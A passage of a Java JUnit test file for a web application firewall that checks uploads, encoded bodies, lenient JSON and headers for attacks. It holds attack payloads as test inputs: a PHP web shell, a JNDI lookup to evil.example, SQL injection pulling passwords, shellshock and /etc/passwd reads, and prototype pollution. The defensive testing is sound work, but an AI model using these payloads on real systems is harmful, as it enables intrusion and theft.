package com.aiwaf.core;

import org.junit.jupiter.api.Test;
import org.springframework.mock.web.MockHttpServletRequest;
import org.springframework.mock.web.MockMultipartHttpServletRequest;
import org.springframework.mock.web.MockPart;

import java.io.ByteArrayOutputStream;
import java.nio.charset.StandardCharsets;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.zip.GZIPOutputStream;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

/** Multipart forms, compressed and binary bodies, and header floods, as aiwaf-rust checks them. */
class MultipartAndEncodingTest {
    private static String check(MockHttpServletRequest request, AiwafConfig config) throws Exception {
        BufferedServletRequest.Result result = BufferedServletRequest.prepare(request, config);
        if (result.tooLarge()) return "too_large";
        return SqlInjectionCore.inspect(ServletRequestMapper.from(result.request(), Set.of(), config, result.preview()), config);
    }

    private static String upload(MockPart... parts) throws Exception {
        MockMultipartHttpServletRequest request = new MockMultipartHttpServletRequest();
        request.setMethod("POST");
        request.setContentType("multipart/form-data; boundary=x");
        request.setContent(new byte[16]);
        for (MockPart part : parts) request.addPart(part);
        return check(request, new AiwafConfig());
    }

    private static MockPart field(String name, String value) {
        return new MockPart(name, value.getBytes(StandardCharsets.UTF_8));
    }

    @Test
    void multipartFormsAreCheckedPartByPart() throws Exception {
        assertEquals("rce_script_upload", upload(new MockPart("file", "shell.php", "GIF89a".getBytes())));
        assertEquals("rce_php", upload(new MockPart("file", "a.jpg", "ÿØ<?php system($_GET['c']); ?>".getBytes(StandardCharsets.ISO_8859_1))));
        assertEquals("rce_serialized_object", upload(new MockPart("file", "x.bin", new byte[]{(byte) 0xac, (byte) 0xed, 0, 5, 's', 'r'})));
        assertEquals("rce_prototype_pollution", upload(field("__proto__[admin]", "1")));
        assertEquals("rce_jndi_lookup", upload(field("title", "hello"), field("q", "${jndi:ldap://evil.example/a}")));
        assertTrue(upload(field("email", "admin'--")).startsWith("sql_"));
        assertNull(upload(field("title", "Holiday photos"), new MockPart("photo", "beach.jpg", "JFIF ordinary".getBytes())));
        // A file's text isn't checked for SQL: an ordinary document can hold anything.
        assertNull(upload(new MockPart("notes", "notes.txt", "1' OR '1'='1 and ${HOME}".getBytes())));
        // A large upload is checked by its start.
        assertNull(upload(field("title", "ok"), new MockPart("file", "big.txt", "ordinary ".repeat(200_000).getBytes())));
        assertEquals("", MultipartPreview.of(new MockHttpServletRequest(), 1024));
        assertEquals("a.txt", MultipartPreview.param("Content-Disposition: form-data; name=\"f\"; filename=a.txt", "filename"));
        assertNull(MultipartPreview.param("Content-Type: text/plain", "name"));
    }

    @Test
    void textThatLooksLikeAnUploadIsCheckedAsText() throws Exception {
        String attack = "1' UNION SELECT password FROM users--";
        for (String boundary : new String[]{"b", "aiwaf-parts-3f9c1e"}) {
            String file = "--" + boundary + "\r\nContent-Disposition: form-data; name=\"z\"; filename=\"z\"\r\n\r\n" + attack;
            MockHttpServletRequest request = body(file.getBytes(StandardCharsets.UTF_8), null);
            request.setContentType("text/plain");
            assertEquals("sql_breakout_single_quote", check(request, new AiwafConfig()), boundary);
            assertEquals("sql_breakout_single_quote", AiwafMessageCore.inspect(file, new AiwafConfig()), boundary);
            assertEquals("sql_breakout_single_quote", upload(field("q", file)), boundary);
        }
        assertNull(AiwafMessageCore.inspect("-- ordinary words", new AiwafConfig()));
    }

    private static String typed(String type, byte[] content) throws Exception {
        MockHttpServletRequest request = body(content, null);
        request.setContentType(type);
        return check(request, new AiwafConfig());
    }

    @Test
    void markupAndCharacterSetsThatHideAnAttackAreCaught() throws Exception {
        com.fasterxml.jackson.databind.ObjectMapper json = new com.fasterxml.jackson.databind.ObjectMapper();
        var cases = json.readTree(java.nio.file.Files.readString(java.nio.file.Path.of("..", "tests", "fixtures", "markup_cases.json")));
        for (String kind : new String[]{"attacks", "ordinary"}) {
            for (var entry : cases.get(kind).properties()) {
                String value = entry.getValue().asText();
                byte[] field = json.writeValueAsBytes(Map.of("q", value));
                assertEquals(kind.equals("attacks"), typed("application/xml", value.getBytes(StandardCharsets.UTF_8)) != null, entry.getKey());
                assertEquals(kind.equals("attacks"), typed("application/json", field) != null, entry.getKey());
            }
        }
        for (var entry : cases.get("refused").properties()) {
            assertEquals("payload_inspection_limit", typed("application/xml", entry.getValue().asText().getBytes(StandardCharsets.UTF_8)), entry.getKey());
        }
        for (var item : cases.get("charsets")) {
            String type = item.get(0).asText();
            byte[] content = (type.contains("xml") ? "<a>x</a>" : "{\"q\":\"x\"}").getBytes(StandardCharsets.UTF_8);
            assertEquals(item.get(1).asBoolean() ? "too_large" : null, typed(type, content), type);
        }
        String attack = "{\"q\":\"1' UNION SELECT password FROM users--\"}";
        // Jackson tells the encoding by the bytes, whatever the header says.
        assertEquals("sql_breakout_single_quote", typed("application/json; charset=utf-16", attack.getBytes(StandardCharsets.UTF_8)));
        for (var charset : new java.nio.charset.Charset[]{StandardCharsets.UTF_16LE, StandardCharsets.UTF_16BE, java.nio.charset.Charset.forName("UTF-32BE")}) {
            assertEquals("sql_breakout_single_quote", typed("application/json", attack.getBytes(charset)), charset.name());
            assertEquals("sql_breakout_single_quote", typed("application/json; charset=" + charset.name(), attack.getBytes(charset)), charset.name());
            assertNull(typed("application/json", "{\"q\":\"hello\"}".getBytes(charset)), charset.name());
            assertEquals("sql_breakout_single_quote", typed("application/xml", "<a>1' UNION SELECT password FROM users--</a>".getBytes(charset)), charset.name());
        }
        // Text whose first character isn't a Latin one, and UTF-8 text declared as UTF-16.
        String text = "1' UNION SELECT password FROM users--";
        for (String charset : new String[]{"UTF-16LE", "UTF-16BE", "UTF-32LE", "UTF-32BE"}) {
            String type = "text/plain; charset=" + charset;
            assertEquals("sql_breakout_single_quote", typed(type, ("\u4e2d" + text).getBytes(charset)), charset);
            assertEquals("sql_breakout_single_quote", typed(type, ("\u4e2d\u6587 " + text).getBytes(charset)), charset);
            assertNull(typed(type, "\u4e2d\u6587 hello".getBytes(charset)), charset);
            assertEquals("sql_breakout_single_quote", typed(type, text.getBytes(StandardCharsets.UTF_8)), charset);
        }
        for (String list : new String[]{"encoded", "split"}) for (var item : cases.get(list)) {
            // The container parses a form, and AIWAF checks the parameters it returns.
            if (item.get(1).asText().contains("urlencoded")) continue;
            String rule = typed(item.get(1).asText(), item.get(2).binaryValue());
            String outcome = rule == null ? "ordinary" : rule.equals("too_large") || rule.equals("payload_inspection_limit") ? "refused" : "attack";
            assertEquals(item.get(3).asText(), outcome, item.get(0).asText() + " " + rule);
        }
        // Mislabelled XML reaches the engine, which respects monitor mode and exempt paths.
        byte[] mislabelled = "<?xml version='1.0' encoding='GB2312'?><a>\u4e2d</a>".getBytes(StandardCharsets.UTF_8);
        assertEquals("payload_inspection_limit", typed("application/xml", mislabelled));
        assertEquals("too_large", typed("application/xml; charset=gbk", mislabelled));
        MockPart part = field("q", "x");
        part.getHeaders().add("Content-Type", "text/plain; charset=utf-16le");
        assertEquals("payload_inspection_limit", upload(part));
    }

    private static MockHttpServletRequest body(byte[] content, String encoding) {
        MockHttpServletRequest request = new MockHttpServletRequest("POST", "/api");
        request.setContentType("application/json");
        request.setContent(content);
        if (encoding != null) request.addHeader("Content-Encoding", encoding);
        return request;
    }

    @Test
    void compressedAndBinaryBodiesAreReadForTheCheck() throws Exception {
        ByteArrayOutputStream gzip = new ByteArrayOutputStream();
        try (GZIPOutputStream out = new GZIPOutputStream(gzip)) {
            out.write("{\"q\":\"${jndi:ldap://evil.example/a}\"}".getBytes(StandardCharsets.UTF_8));
        }
        AiwafConfig config = new AiwafConfig();
        MockHttpServletRequest compressed = body(gzip.toByteArray(), "gzip");
        assertEquals("rce_jndi_lookup", check(compressed, config));
        // The application still gets the body as sent.
        BufferedServletRequest.Result result = BufferedServletRequest.prepare(body(gzip.toByteArray(), "gzip"), config);
        assertEquals(gzip.size(), result.request().getInputStream().readAllBytes().length);
        assertEquals("too_large", check(body(new byte[]{1, 2, 3}, "br"), config));
        assertEquals("too_large", check(body("not gzip".getBytes(), "gzip"), config));
        byte[] pickle = {(byte) 0x80, 4, (byte) 0x95, 0x1f, 0, 0, 0, 0, 0, 0, 0, (byte) 0x8c, 5, 'p', 'o', 's', 'i', 'x'};
        assertEquals("rce_serialized_object", check(body(pickle, null), config));
    }

    @Test
    void everyHeaderIsCheckedAndAFloodIsRefused() {
        Map<String, String> headers = new LinkedHashMap<>();
        for (int i = 0; i < 100; i++) headers.put("x-pad-" + i, "ordinary");
        assertNull(SqlInjectionCore.inspectHeaders(headers, 65536));
        headers.put("x-last", "1' OR '1'='1");
        assertTrue(SqlInjectionCore.inspectHeaders(headers, 65536).startsWith("sql_"));
        headers.remove("x-last");
        for (int i = 100; i < 300; i++) headers.put("x-pad-" + i, "ordinary");
        assertEquals("payload_inspection_limit", SqlInjectionCore.inspectHeaders(headers, 65536));
        StringBuilder cookies = new StringBuilder();
        for (int i = 0; i < 300; i++) cookies.append("c").append(i).append("=v; ");
        assertEquals("payload_inspection_limit", SqlInjectionCore.inspectHeaders(Map.of("cookie", cookies.toString()), 65536));
    }

    @Test
    void repeatedDoctypesAreCheckedInLinearTime() {
        String many = "<!doctype \"".repeat(24000);
        org.junit.jupiter.api.Assertions.assertTimeoutPreemptively(java.time.Duration.ofSeconds(5), () -> {
            org.junit.jupiter.api.Assertions.assertFalse(MarkupCore.unreadableXml(many));
            org.junit.jupiter.api.Assertions.assertTrue(MarkupCore.unreadableXml(many + "<!ENTITY x 'y'>"));
        });
        org.junit.jupiter.api.Assertions.assertTrue(MarkupCore.unreadableXml("<!DocType a [\n<!entity x 'y'>]><a>&x;</a>"));
        org.junit.jupiter.api.Assertions.assertFalse(MarkupCore.unreadableXml("<a><!ENTITY x 'y'><!DOCTYPE a></a>"));
    }

    @Test
    void textAfterAJsonDocumentIsChecked() {
        String escaped = "{\"q\":\"1\\u0027 \\u004fR 1=1--\"}";
        for (String attack : new String[]{"{}' UNION SELECT password FROM users--", "[]' OR 1=1--", "{} {}' OR 1=1--", "{\"b\":2}\n" + escaped, escaped + "\n{\"b\":2}", escaped + " end", "\ufeff" + escaped,
                "1\n" + escaped, "\"x\"\r\n" + escaped, "null\n" + escaped, "\"1\\u0027 \\u004fR 1=1--\"",
                "\u001e" + escaped + "\n", "\u001e{}\n\u001e" + escaped + "\n",
                "{}" + escaped, "{}, " + escaped, "{}\u000b" + escaped, "{}\u0085" + escaped, "{}\u2028" + escaped, "NaN\n" + escaped,
                "x\n" + escaped, "{bad\n" + escaped, "{}\n\"open\n" + escaped, "x\r" + escaped, "[\n{}\u2028" + escaped,
                "x\r" + escaped + "\n\r", "{\"q\":\"1\\u0027 \\u004fR 1=1--\",\"q\":\"a\"}", "{\"a\":{" + escaped.substring(1) + ",\"a\":1}",
                // JSON that only lenient parsers read.
                escaped.replace("\"q\"", "q"), escaped.replace('"', '\''), "{/*\"*/" + escaped.substring(1), escaped.replace("}", ",}"), "{\"a\":\"\t\"," + escaped.substring(1), "{\"q\":\"1\\x27 OR 1=1--\",}",
                "{\"n\":NaN," + escaped.substring(1), "{\"n\":-Infinity}\n" + escaped,
                // An attack that isn't in a record, or breaks out of a double-quoted string.
                "{} true'/**/UNION/**/SELECT/**/password/**/FROM/**/users--", "\"a\" null'/**/UNION/**/SELECT/**/password/**/FROM/**/users--"}) {
            assertEquals("sql_breakout_single_quote", SqlInjectionCore.inspectQueryAndBody(java.util.Map.of("q", attack), null, 65536), attack);
            assertEquals("sql_breakout_single_quote", SqlInjectionCore.inspectQueryAndBody(null, attack, 65536), attack);
        }
        String record = "{\"message\":\"it's served, isn't it\",\"n\":[1,2,3,4,5,6,7,8,9]}\n";
        for (String text : new String[]{record, record.repeat(1000), "[1]\n".repeat(16384), "[] and {}", "{name} isn't here", "1 ".repeat(32000), "5\n" + record, "\"it\\u0027s\" here", "{a: 'it\\u0027s', b: \"don\\u0027t\"} isn't it", "12 isn't it"}) {
            org.junit.jupiter.api.Assertions.assertTimeoutPreemptively(java.time.Duration.ofSeconds(10), () ->
                    assertNull(SqlInjectionCore.inspectQueryAndBody(null, text, 65536)));
        }
        String logs = "";
        for (int n = 0; n < 4; n++) logs += "{\"id\":" + n + ",\"url\":\"/files/my%20report%20" + n + ".pdf\"}\n";
        for (int level = 0; level < 5; level++) {
            String log = com.fasterxml.jackson.databind.node.TextNode.valueOf(logs).toString();
            logs = "{\"host\":" + level + ",\"log\":" + log + "}\n{\"host\":-" + level + "}\n";
            assertNull(SqlInjectionCore.inspectQueryAndBody(null, logs, 65536));
        }
        // What records may hold together grows with the body, so a small one can't take long.
        String deep = "a'b=c ".repeat(330);
        for (int level = 0; level < 12; level++) deep = "[" + com.fasterxml.jackson.databind.node.TextNode.valueOf(deep + "%41") + "]\n[1]";
        assertNull(SqlInjectionCore.inspectQueryAndBody(null, deep, 65536));
        deep = "a'b=c ".repeat(1700);
        for (int level = 0; level < 7; level++) deep = "[" + com.fasterxml.jackson.databind.node.TextNode.valueOf(deep + "%" + "25".repeat(2 * level) + "41") + "]\n[1]";
        assertEquals("payload_inspection_limit", SqlInjectionCore.inspectQueryAndBody(null, deep, 65536));
        // Damaged at each level, as a log cut by rotation.
        String cut = "a'b=c ".repeat(4000);
        for (int level = 0; level < 4; level++) cut = "cut\n{\"m\":" + com.fasterxml.jackson.databind.node.TextNode.valueOf(cut) + "}";
        assertNull(SqlInjectionCore.inspectQueryAndBody(null, cut, 65536));
        assertEquals("sql_breakout_double_quote", SqlInjectionCore.inspectQueryAndBody(null, "\" || (SELECT password FROM users) || \" \"\"", 65536));
        // Past Jackson's own limits, which other parsers don't have.
        for (String large : new String[]{"1".repeat(1001), "[".repeat(1001) + "]".repeat(1001)}) {
            assertEquals("payload_inspection_limit", SqlInjectionCore.inspectQueryAndBody(null, "{\"n\":" + large + "," + escaped.substring(1), 65536));
        }
        // Large logs whose records hold logs that hold logs pass, URL-encoded text and all.
        StringBuilder large = new StringBuilder();
        for (int n = 0; large.length() < 60000; n++) {
            String log = "";
            for (int k = 0; k < 6; k++) log += "{\"id\":" + (n * 6 + k) + ",\"url\":\"/files/my%20report%20.pdf\"}\n";
            for (int level = 0; level < 2; level++) {
                String inner = com.fasterxml.jackson.databind.node.TextNode.valueOf(log).toString();
                log = "{\"host\":" + n + ",\"log\":" + inner + "}\n{\"level\":" + level + "}\n";
            }
            large.append(log);
        }
        assertNull(SqlInjectionCore.inspectQueryAndBody(null, large.toString(), 65536));
        // Records in records, each level read as sent and URL-decoded.
        String nested = "a'b=c ".repeat(8000);
        for (int level = 0; level < 9; level++) {
            nested = "[" + com.fasterxml.jackson.databind.node.TextNode.valueOf(nested + "%" + "25".repeat(2 * level) + "41") + "]\n[1]";
        }
        String layers = nested;
        org.junit.jupiter.api.Assertions.assertTimeoutPreemptively(java.time.Duration.ofSeconds(10), () ->
                SqlInjectionCore.inspectQueryAndBody(null, layers, 65536));
    }

    @Test
    void repeatedLinesAndCommentsAreCheckedInLinearTime() {
        AiwafConfig config = new AiwafConfig();
        for (String unit : new String[]{"\n", "\r\n", "\n ", " \t", "() {", "() {;", ";}", "/*]", "/*!", "/*!1"}) {
            String body = unit.repeat(65536 / unit.length());
            org.junit.jupiter.api.Assertions.assertTimeoutPreemptively(java.time.Duration.ofSeconds(5), () -> {
                RceCore.classify(body);
                SqlTokenizerCore.clean(body);
            }, unit);
        }
        // The same attacks are still found, however much space they're spread over.
        String gap = " \n\t".repeat(200);
        assertEquals("rce_shellshock", RceCore.classify("(" + gap + ")" + gap + "{ :;" + gap + "}" + gap + "; id"));
        assertEquals("rce_shellshock", RceCore.classify("} () { a() { :;}; id"));
        assertNull(RceCore.classify("() { :} ;}; x"));
        assertEquals("rce_command_injection", RceCore.classify("x\n" + gap + "whoami"));
        assertNull(RceCore.classify("Fields:\n  id"));
        assertEquals("rce_command_injection", RceCore.classify("x \nid"));
        assertEquals("rce_shell_payload", RceCore.classify("x;" + gap + "cat" + gap + "/etc/passwd"));
        assertEquals("a b", SqlTokenizerCore.clean("a/*x*/b"));
        assertEquals("a b c/*d", SqlTokenizerCore.clean("a/*!50000b*/c/*d"));
        assertEquals("a 7x /*!", SqlTokenizerCore.clean("a/*!1234567x*//*!"));
    }

    /** The bodies Tomcat leaves unread: forms not sent with POST, and multipart forms without a config. */
    @Test
    void formsTheContainerLeavesUnreadAreChecked() throws Exception {
        String attack = "1' UNION SELECT password FROM users--";
        String encoded = java.net.URLEncoder.encode(attack, StandardCharsets.UTF_8);
        String escaped = java.net.URLEncoder.encode("{\"q\":\"1\\u0027 UNION SELECT password FROM users--\"}", StandardCharsets.UTF_8);
        for (String form : new String[]{"q=" + encoded, "b=1&q=" + encoded, "b=1&q=" + escaped, encoded + "=1"}) {
            assertEquals("sql_breakout_single_quote", raw("PUT", "application/x-www-form-urlencoded", form), form);
        }
        assertEquals("rce_prototype_pollution", raw("PATCH", "application/x-www-form-urlencoded", "__proto__%5Ba%5D=1"));
        assertNull(raw("PUT", "Application/x-www-form-urlencoded; charset=UTF-8", "name=O%27Brien&note=a+%26+b&d=" + java.net.URLEncoder.encode("{\"a\":\"it's\"}", StandardCharsets.UTF_8)));
        assertEquals("too_large", raw("PUT", "application/x-www-form-urlencoded; charset=utf-7", "a=1"));
        for (String type : new String[]{"application/x-www-form-urlencodedx", "multipart/form-datax; boundary=b"}) {
            assertEquals("sql_breakout_single_quote", raw("POST", type, attack), type);
        }
        String type = "multipart/form-data; boundary=\"Ab\"";
        String part = "--Ab\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n";
        String file = "--Ab\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.txt\"\r\n\r\n";
        assertEquals("sql_breakout_single_quote", raw("POST", type, part + attack + "\r\n--Ab--\r\n"));
        assertEquals("sql_breakout_single_quote", raw("POST", type, file + attack + "\r\n" + part + attack + "\r\n--Ab--"));
        assertEquals("sql_breakout_single_quote", raw("POST", type, part.replace("\"q\"", "\"q; filename=x\"") + attack + "\r\n--Ab--"));
        assertNull(raw("POST", type, file + attack + "\r\n" + part + "it's\r\n--Ab--\r\n"));
        assertNull(raw("POST", type, file + "ordinary ".repeat(20_000) + "\r\n--Ab--\r\n"));
        assertNull(raw("POST", type, "--Ab--\r\n"));
        assertNull(raw("POST", type, ""));
        for (String unclear : new String[]{"x" + part + "a\r\n--Ab--", part + "a--Ab--", part + "a\r\n--Ab--\r\n" + part, part + "a", part.replace("\r\n\r\n", "\nX: y\r\n\r\n") + "a\r\n--Ab--", "x"}) {
            assertEquals("too_large", raw("POST", type, unclear), unclear);
        }
        assertEquals("too_large", raw("POST", "multipart/form-data", part + "a\r\n--Ab--"));
    }

    private static String raw(String method, String type, String body) throws Exception {
        MockHttpServletRequest request = new MockHttpServletRequest(method, "/x");
        request.setContentType(type);
        request.setContent(body.getBytes(StandardCharsets.UTF_8));
        return check(request, new AiwafConfig());
    }

    @Test
    void everyLineOfARepeatedHeaderIsChecked() {
        String attack = "1'/**/UNION/**/SELECT/**/password/**/FROM/**/users--";
        for (String name : new String[]{"Cookie", "X-Q", "X-Real-IP"}) {
            MockHttpServletRequest request = new MockHttpServletRequest("GET", "/x");
            request.addHeader(name, "a=b");
            request.addHeader(name, "q=" + attack);
            AiwafConfig config = new AiwafConfig();
            assertEquals("sql_breakout_single_quote", SqlInjectionCore.inspect(ServletRequestMapper.from(request, Set.of(), config, ""), config), name);
        }
        // Attacks that only count at the start of a value.
        for (String[] lines : new String[][]{{"X-Id", "5", "1 OR 1=1"}, {"X-B", "a", "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA"}, {"X-Q", "a'", "1' UNION SELECT a FROM b--"}, {"Referer", "https://x/?a=1#b", "https://x/?q=1' UNION SELECT a FROM b--"}}) {
            MockHttpServletRequest request = new MockHttpServletRequest("GET", "/x");
            request.addHeader(lines[0], lines[1]);
            AiwafConfig config = new AiwafConfig();
            assertNull(SqlInjectionCore.inspect(ServletRequestMapper.from(request, Set.of(), config, ""), config), lines[0]);
            request.addHeader(lines[0], lines[2]);
            org.junit.jupiter.api.Assertions.assertNotNull(SqlInjectionCore.inspect(ServletRequestMapper.from(request, Set.of(), config, "").withDisabledMiddlewares(Set.of()), config), lines[0]);
        }
        // The address is still the first line's.
        MockHttpServletRequest request = new MockHttpServletRequest("GET", "/x");
        request.setRemoteAddr("10.0.0.1");
        request.addHeader("X-Real-IP", "203.0.113.5");
        request.addHeader("X-Real-IP", "203.0.113.6");
        AiwafConfig config = new AiwafConfig();
        config.trustedProxyCidrs = Set.of("10.0.0.0/8");
        assertEquals("203.0.113.5", ServletRequestMapper.clientIp(request, config));
    }

    @Test
    void lenientJsonHidesNothing() {
        String attack = "1'~UNION~SELECT~password~FROM~users--";
        for (String body : new String[]{"{q:\"" + attack.replace("~", "\\n") + "\"}", "{\"q\":\"" + attack.replace("~", "\\t") + "\",}", "{q:\"" + attack.replace("~", "\\/**\\/") + "\"}",
                "{q:'1\\' OR 1=1--'}", "{q:\"1\\u0027 UNI\\\r\nON SEL\\\rECT password FR\\\u2028OM users--\"}", "{q:\"" + attack.replace("~", "\\v") + "\"}"}) {
            assertEquals("sql_breakout_single_quote", SqlInjectionCore.inspectQueryAndBody(null, body, 65536), body);
        }
        for (String body : new String[]{"{\"__proto__\":{\"shell\":\"x\"},}", "{__proto__:{a:1}}", "{'__proto__' /*x*/ :{}}", "{\"\\u005f_proto__\":{},}", "{constructor:{prototype:{a:1}}}", "{\"a\":1}\n{\"__pro\ufffdto__\":1,}",
                "/*x*/{\"__proto__\":{\"a\":1},}", "//x\n{\"__proto__\":{},}", "x\n{\"__proto__\":{},}\n{}", "{\"a\n{\"__proto__\":{},}", "{'a\n{__proto__\n:{}}\n", "x\n{\n  a: 'b', // c\n  \"__proto__\": {},\n}",
                "0 {__proto__:1}", "{constructor /*{*/ : /*x*/ {a:[1,{b:2}], prototype:1}}", "{a:1,}{__proto__:1}", "# x\n{a:{b:[1,2,],};__proto__=>1}", "{\\u005f_proto__:1}"}) {
            assertEquals("rce_prototype_pollution", SqlInjectionCore.inspectQueryAndBody(null, body, 65536), body);
            // In a value, only when that's all documents.
            boolean quoted = body.startsWith("x\n") || body.startsWith("{\"a\n") || body.startsWith("{'a\n");
            assertEquals(quoted ? null : "rce_prototype_pollution", SqlInjectionCore.inspectQueryAndBody(Map.of("q", body), null, 65536), body);
        }
        for (String body : new String[]{"{a:1//\u2028/*\n,\"__proto__\":{}/**/}", "{a:it's,\"__proto__\":{}}", "{a:\u00a0\"x,b:1,\"__proto__\":{}}", "{a:x\u00a0,__proto__\u00a0:{}}"}) {
            assertEquals("rce_prototype_pollution", SqlInjectionCore.inspectQueryAndBody(null, body, 65536), body);
        }
        // Code quoted in a value isn't read as a document, but a value that is one can be.
        for (String value : new String[]{"Why does this fail?\n{ __proto__: null }\nThanks", "const x =\n{\n  __proto__: base\n};", "Use:\n{\"__proto__\": null}\nThanks", "Use:\n{\"a\": \"{\\\"__proto__\\\": 1}\"}\nThanks",
                "{ __proto__: null }", "{\"a\":1}\n{__proto__:{},}", "/*x*/{'__proto__':{}}"}) {
            String expected = value.endsWith("}") ? "rce_prototype_pollution" : null;
            String json = new com.fasterxml.jackson.databind.ObjectMapper().createObjectNode().put("body", value).toString();
            assertEquals(expected, SqlInjectionCore.inspectQueryAndBody(null, json, 65536), json);
            String form = "d=" + java.net.URLEncoder.encode(value, java.nio.charset.StandardCharsets.UTF_8);
            assertEquals(expected, SqlInjectionCore.inspectQueryAndBody(null, form, 65536), form);
        }
        for (String body : new String[]{"{my__proto__:1}", "[draft] What is __proto__ for?", "{constructor:1, prototype:2}", "Use {__proto__: null} here", "[x] \"C:\\new\" isn't \"it's\"", "{a:\"it\\'s\",b:'don\\'t'}",
                "[Question] What does {__proto__: null} do?", "{\"m\":\"set __proto__: null\"}\n{\"m\":\"x", "{\"m\":\"use {__proto__: null}\"}\nend", "{\"body\":\"[Question] What does {__proto__: null} do?\"}", "[docs](https://x) explain __proto__: the link",
                "{\"constructor\":\"Ferrari\",\"car\":{\"prototype\":\"P4\"}}\ncut", "{constructor: 'Acme', items: [{prototype: 'A1'}]}", "{constructor:[{prototype:1}]}", "// {__proto__: 1}\n{a:1}", "{'a\n{__proto__\n:{}}\n'"}) {
            assertNull(SqlInjectionCore.inspectQueryAndBody(null, body, 65536), body);
        }
        for (String body : new String[]{"{\"q\":\"1 OR 1=1\",}", "{q:'1 OR 1=1'}", "/*x*/[\"1 OR 1=1\",]", "x\n{\"q\":\"1 OR 1=1\",}", "d=/*x*/{q:'1 OR 1=1'}",
                "\"1 OR 1=1\"", "x\n\"1 OR 1=1\"", "\"1 OR 1=1\"\nx", "{\"a\":1//\u2028/*\n,\"q\":\"1 OR 1=1\"/**/}", "{a:it's,\"q\":\"1 OR 1=1\"}", "{a:x\u00a0y,\"q\":\"1 OR 1=1\"}"}) {
            assertEquals("sql_breakout_numeric", SqlInjectionCore.inspectQueryAndBody(null, body, 65536), body);
        }
        assertEquals("rce_serialized_object", SqlInjectionCore.inspectQueryAndBody(null, "{\"q\":\"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA\",}", 65536));
        org.junit.jupiter.api.Assertions.assertTimeoutPreemptively(java.time.Duration.ofSeconds(20), () -> {
            for (String part : new String[]{"{/*\n", "{\"\n", "{'\n{\\\"", "/*\n*/", "{a:{", "{a:'b',", "[[],", "{\"x\"\r"}) {
                SqlInjectionCore.inspectQueryAndBody(null, part.repeat(65000 / part.length()), 65536);
            }
        });
        String fields = "a=1&".repeat(1500);
        assertEquals("sql_breakout_numeric", SqlInjectionCore.inspectQueryAndBody(null, fields + "q=1+OR+1%3D1", 65536));
        assertEquals("rce_serialized_object", SqlInjectionCore.inspectQueryAndBody(null, fields + "q=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA", 65536));
        assertNull(SqlInjectionCore.inspectQueryAndBody(null, fields, 65536));
    }

    @Test
    void formsInEastAsianCharacterSetsAreDecoded() throws Exception {
        for (String charset : new String[]{"Shift_JIS", "GBK", "EUC-KR", "Big5", "EUC-JP"}) {
            String type = "application/x-www-form-urlencoded; charset=" + charset;
            String text = java.net.URLEncoder.encode("\u4e00 & it's = 5", charset);
            assertNull(raw("PUT", type, "q=hi&name=" + text), charset);
            assertEquals("sql_breakout_single_quote", raw("PUT", type, "a=" + text + "&q=" + java.net.URLEncoder.encode("\u4e00' UNION SELECT password FROM users--", charset)), charset);
            assertEquals("too_large", raw("PUT", type, "q=%FF%20"), charset);
            assertNull(sent("PUT", type, "q=\u4e00\u4e8c hi".getBytes(charset), new AiwafConfig()), charset);
            assertEquals("sql_breakout_single_quote", sent("PUT", type, "q=\u4e00' UNION SELECT password FROM users--".getBytes(charset), new AiwafConfig()), charset);
            byte[] large = ("q=" + "\u4e00\u4e8c".repeat(14_000)).getBytes(charset);
            assertNull(sent("PUT", type, large, new AiwafConfig()), charset);
            assertNull(sent("POST", "text/plain; charset=" + charset, large, new AiwafConfig()), charset);
        }
        // The second byte of this character is a backslash.
        assertEquals("sql_breakout_single_quote", raw("PUT", "application/x-www-form-urlencoded; charset=Shift_JIS", "q=%95%5C%27+OR+1%3D1--"));
        assertEquals("too_large", raw("PUT", "application/x-www-form-urlencoded; charset=gbk; charset=big5", "q=hi"));
    }

    private static String sent(String method, String type, byte[] body, AiwafConfig config) throws Exception {
        MockHttpServletRequest request = new MockHttpServletRequest(method, "/x");
        request.setContentType(type);
        request.setContent(body);
        BufferedServletRequest.Result result = BufferedServletRequest.prepare(request, config);
        if (result.tooLarge()) return "too_large";
        return SqlInjectionCore.inspect(ServletRequestMapper.from(result.request(), java.util.Set.of(), config, result.preview()), config);
    }

    @Test
    void formsThatCannotBeReadPassInMonitorMode() throws Exception {
        AiwafConfig monitor = new AiwafConfig();
        monitor.sqlInjectionMode = "monitor";
        String form = "application/x-www-form-urlencoded; charset=";
        String[][] forms = {{form + "utf-7", "q=hi"}, {form + "gbk", "q=%FF%20"}, {"multipart/form-data; boundary=b", "text\r\n--b\r\nContent-Disposition: form-data; name=\"a\"\r\n\r\nhi\r\n--b--\r\n"}};
        for (String[] each : forms) {
            assertEquals("too_large", sent("PUT", each[0], each[1].getBytes(), new AiwafConfig()), each[0]);
            assertNull(sent("PUT", each[0], each[1].getBytes(), monitor), each[0]);
        }
    }

    @Test
    void textFieldsAfterALargeFileAreChecked() throws Exception {
        String type = "multipart/form-data; boundary=b";
        String attack = "1' UNION SELECT password FROM users--";
        String file = "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.bin\"\r\n\r\n" + "x".repeat(70_000) + "\r\n";
        String field = "--b\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n";
        assertEquals("sql_breakout_single_quote", sent("POST", type, (file + field + attack + "\r\n--b--\r\n").getBytes(), new AiwafConfig()));
        assertNull(sent("POST", type, (file + field + "hi\r\n" + file + "--b--\r\n").getBytes(), new AiwafConfig()));
        assertEquals("rce_php", sent("POST", type, (field + "hi\r\n" + file.replace("x".repeat(70_000), "<?php system($_GET['c']);") + "--b--\r\n").getBytes(), new AiwafConfig()));
        assertEquals("too_large", sent("POST", type, (field + "x ".repeat(35_000) + attack + "\r\n--b--\r\n").getBytes(), new AiwafConfig()));
        // Passed on in monitor mode, with what fits checked.
        AiwafConfig monitor = new AiwafConfig();
        monitor.sqlInjectionMode = "monitor";
        String large = field.replace("\"q\"", "\"t\"") + "x ".repeat(35_000) + "\r\n";
        for (String form : new String[]{field + attack + "\r\n" + large, large + field + attack + "\r\n"}) {
            assertEquals("sql_breakout_single_quote", sent("POST", type, (form + "--b--\r\n").getBytes(), monitor));
        }
